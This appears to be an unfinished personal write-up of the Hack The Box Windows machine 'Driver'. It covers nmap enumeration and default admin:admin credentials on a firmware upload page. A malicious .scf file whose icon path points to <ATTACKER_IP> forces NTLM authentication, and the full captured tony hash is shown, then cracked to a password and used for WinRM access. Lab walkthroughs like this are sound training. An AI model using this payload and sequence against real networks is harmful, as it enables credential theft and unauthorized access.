---
title: Driver
date: 2026-12-15T00:00:00.000Z
platform: HTB
type: Machines
categories: Windows
image: '[[./attachments/Driver.png]]'
difficulty: 1-Easy
status: active
completed: false
publish: false
---

# Driver

## Driver HTB Machine

![150](../../../../.gitbook/assets/Driver.png)

> \[!summary] TL;DR vuln → foothold → privesc (one line)

| OS      | Difficulty | Released          | Retired | CVE |
| ------- | ---------- | ----------------- | ------- | --- |
| Windows | Easy       | 2nd October, 2021 | Yes     |     |

```mermaid
graph LR
    A[Enumeration] --> B[Foothold] --> C[User] --> D[Root]
```

> \[!info] Step format Each step = **command** (copy-pasteable) → **output** (block or screenshot) → **why** (one line).

***

## Enumeration

### Port Scan

```sh
export TARGET=
mkdir -p recon exploits loot attachments
rustscan -a $TARGET -r 1-65535 --ulimit 6500 -- -Pn -oN recon/rustscan.txt
PORTS=$(grep -E '^[0-9]+/tcp' recon/rustscan.txt | awk -F'/' '{print $1}' | paste -sd ',')
sudo nmap -sC -sV -p $PORTS $TARGET -Pn -oA recon/nmap
```

```
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-15 02:18 SAST
Nmap scan report for 10.129.1.177
Host is up (0.18s latency).

PORT     STATE SERVICE      VERSION

80/tcp   open  http         Microsoft IIS httpd 10.0
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
| http-methods:
|_  Potentially risky methods: TRACE
| http-auth:
| HTTP/1.1 401 Unauthorized\x0D
|_  Basic realm=MFP Firmware Update Center. Please enter password for admin
|_http-server-header: Microsoft-IIS/10.0

135/tcp  open  msrpc        Microsoft Windows RPC

445/tcp  open  microsoft-ds Microsoft Windows 7 - 10 microsoft-ds (workgroup: WORKGROUP)

5985/tcp open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: DRIVER; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 7h00m18s, deviation: 0s, median: 7h00m18s
| smb2-time:
|   date: 2026-12-15T07:19:10
|_  start_date: 2026-12-15T07:13:32
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled but not required
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 49.29 seconds
```

| Port | Service | Version | Note       |
| ---- | ------- | ------- | ---------- |
| 80   |         |         | user-admin |
| 135  |         |         |            |
| 445  |         |         |            |
| 5985 |         |         |            |

### Web : Microsoft IIS httpd 10.0

![](../../../../.gitbook/assets/Driver-1.png)

![](../../../../.gitbook/assets/Driver-2.png)

login creds - admin:admin

![](../../../../.gitbook/assets/Driver-3.png)

`fw_up.php` for Firmware Updates Header `index.php` for the rest of the headers

```bash
gobuster dir -U admin -P admin -u http://10.129.2.171:80 -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt
```

![](../../../../.gitbook/assets/Driver-4.png)

> Select printer model and upload the respective firmware update to our file share.

This indicate that the fireware update is upload to the [SMB](https://en.wikipedia.org/wiki/Server_Message_Block) file share

### SMB : 445

"smb share upload file attack": **NTLM Hash Theft via Malicious Files (`.scf`, `.url`, `.lnk`).** An attacker uploads a specially crafted file (such as an Explorer Command File or Internet Shortcut) containing an icon path pointing back to the attacker's SMB server (`\\attacker-ip\share\icon.ico`). When a legitimate user simply browses the shared folder in Windows Explorer, Windows automatically attempts to fetch the icon over SMB, leaking the user's NetNTLMv2 password hash.

The **SMB share `.scf` file upload attack** (widely documented in security write-ups around 2017–2019) is ==a **forced authentication technique**==. It abuses a writable SMB network share to capture **NetNTLMv2 password hashes** from Windows users without requiring them to click or open the uploaded file

***

## Foothold

* **Vuln / CVE:**
* **Why it works:** When Windows File Explorer opens a directory, it automatically parses the contents of any Windows Explorer Command (.scf) file inside that folder to render its desktop icon.

### Crafting Payload

**Craft the `.scf` Payload:** An attacker creates a malicious `.scf` file whose `IconFile` parameter points to an attacker-controlled IP address via a UNC path:

```
[Shell]
Command=2
IconFile=\\<ATTACKER_IP>\share\icon.ico
[Taskbar]
Command=ToggleDesktop
```

### Start Listener

using responder

```
sudo responder -I tun0
```

![428](../../../../.gitbook/assets/Driver-5.png)

Make sure smb server is `ON`

### Upload to payload and submit

![](../../../../.gitbook/assets/Driver-7.png)

### Capture

![](../../../../.gitbook/assets/Driver-6.png)

```
tony::DRIVER:73c9b34edfc9c6b5:D70A3525BF441EB5666C14E3F7609615:010100000000000000FE5729498FDD0173BF74CBFF8318350000000002000800590041005100430001001E00570049004E002D0044003600390031004900480052004200310037005A0004003400570049004E002D0044003600390031004900480052004200310037005A002E0059004100510043002E004C004F00430041004C000300140059004100510043002E004C004F00430041004C000500140059004100510043002E004C004F00430041004C000700080000FE5729498FDD010600040002000000080030003000000000000000000000000020000046A01C812B5ED687180DFB9E214478B3110D0045FA61F0092C643D02A00F5D8D0A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E0039003600000000000000000000000000
```

### Cracking the hash

```bash
echo "tony::DRIVER:73c9b34edfc9c6b5:D70A3525BF441EB5666C14E3F7609615:010100000000000000FE5729498FDD0173BF74CBFF8318350000000002000800590041005100430001001E00570049004E002D0044003600390031004900480052004200310037005A0004003400570049004E002D0044003600390031004900480052004200310037005A002E0059004100510043002E004C004F00430041004C000300140059004100510043002E004C004F00430041004C000500140059004100510043002E004C004F00430041004C000700080000FE5729498FDD010600040002000000080030003000000000000000000000000020000046A01C812B5ED687180DFB9E214478B3110D0045FA61F0092C643D02A00F5D8D0A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E0039003600000000000000000000000000" > loot/tony.hash
# Using Hashcat 
hashcat --identify loot/tony.hash
hashcat -m 5600 loot/tony.hash  /usr/share/wordlists/rockyou.txt
hashcat loot/tony.hash --show
```

![](../../../../.gitbook/assets/Driver-8.png)

![926](../../../../.gitbook/assets/Driver-9.png)

tony:liltony

### Access tony via winrm

```sh
nxc winrm 10.129.2.171 -u tony -p liltony
evil-winrm -i $TARGET -u tony -p liltony
```

![](<../../../../.gitbook/assets/Pasted image 20261219000354.png>)

### User flag

```powershell
Get-ChildItem -Path C:\Users\tony -Recurse -Filter "user.txt" -File
type C:\Users\tony\Desktop\user.txt
```

![](../../../../.gitbook/assets/Driver-10.png)

***

## Lateral Movement (optional)

***

## Privilege Escalation

* **Vector:**
* **Why it works:**

### Steps

***

## Loot

| User | Secret | Service | Found in |
| ---- | ------ | ------- | -------- |
|      |        |         |          |

* [ ] user.txt: <redacted>
* [ ] root.txt

***

## Remediation

| Finding | Fix |
| ------- | --- |
|         |     |

***

## Lessons

* **Missed / slow:**
* **New technique:**
* **Best tools:**
* **Review in CPTS module:**

***

## Reusable

***

## Resources

***

## Raw Log

> Append-only. `HH:MM` + command + key output + dead ends. No polish. Delete before publishing.

***

## Proof of Pwned
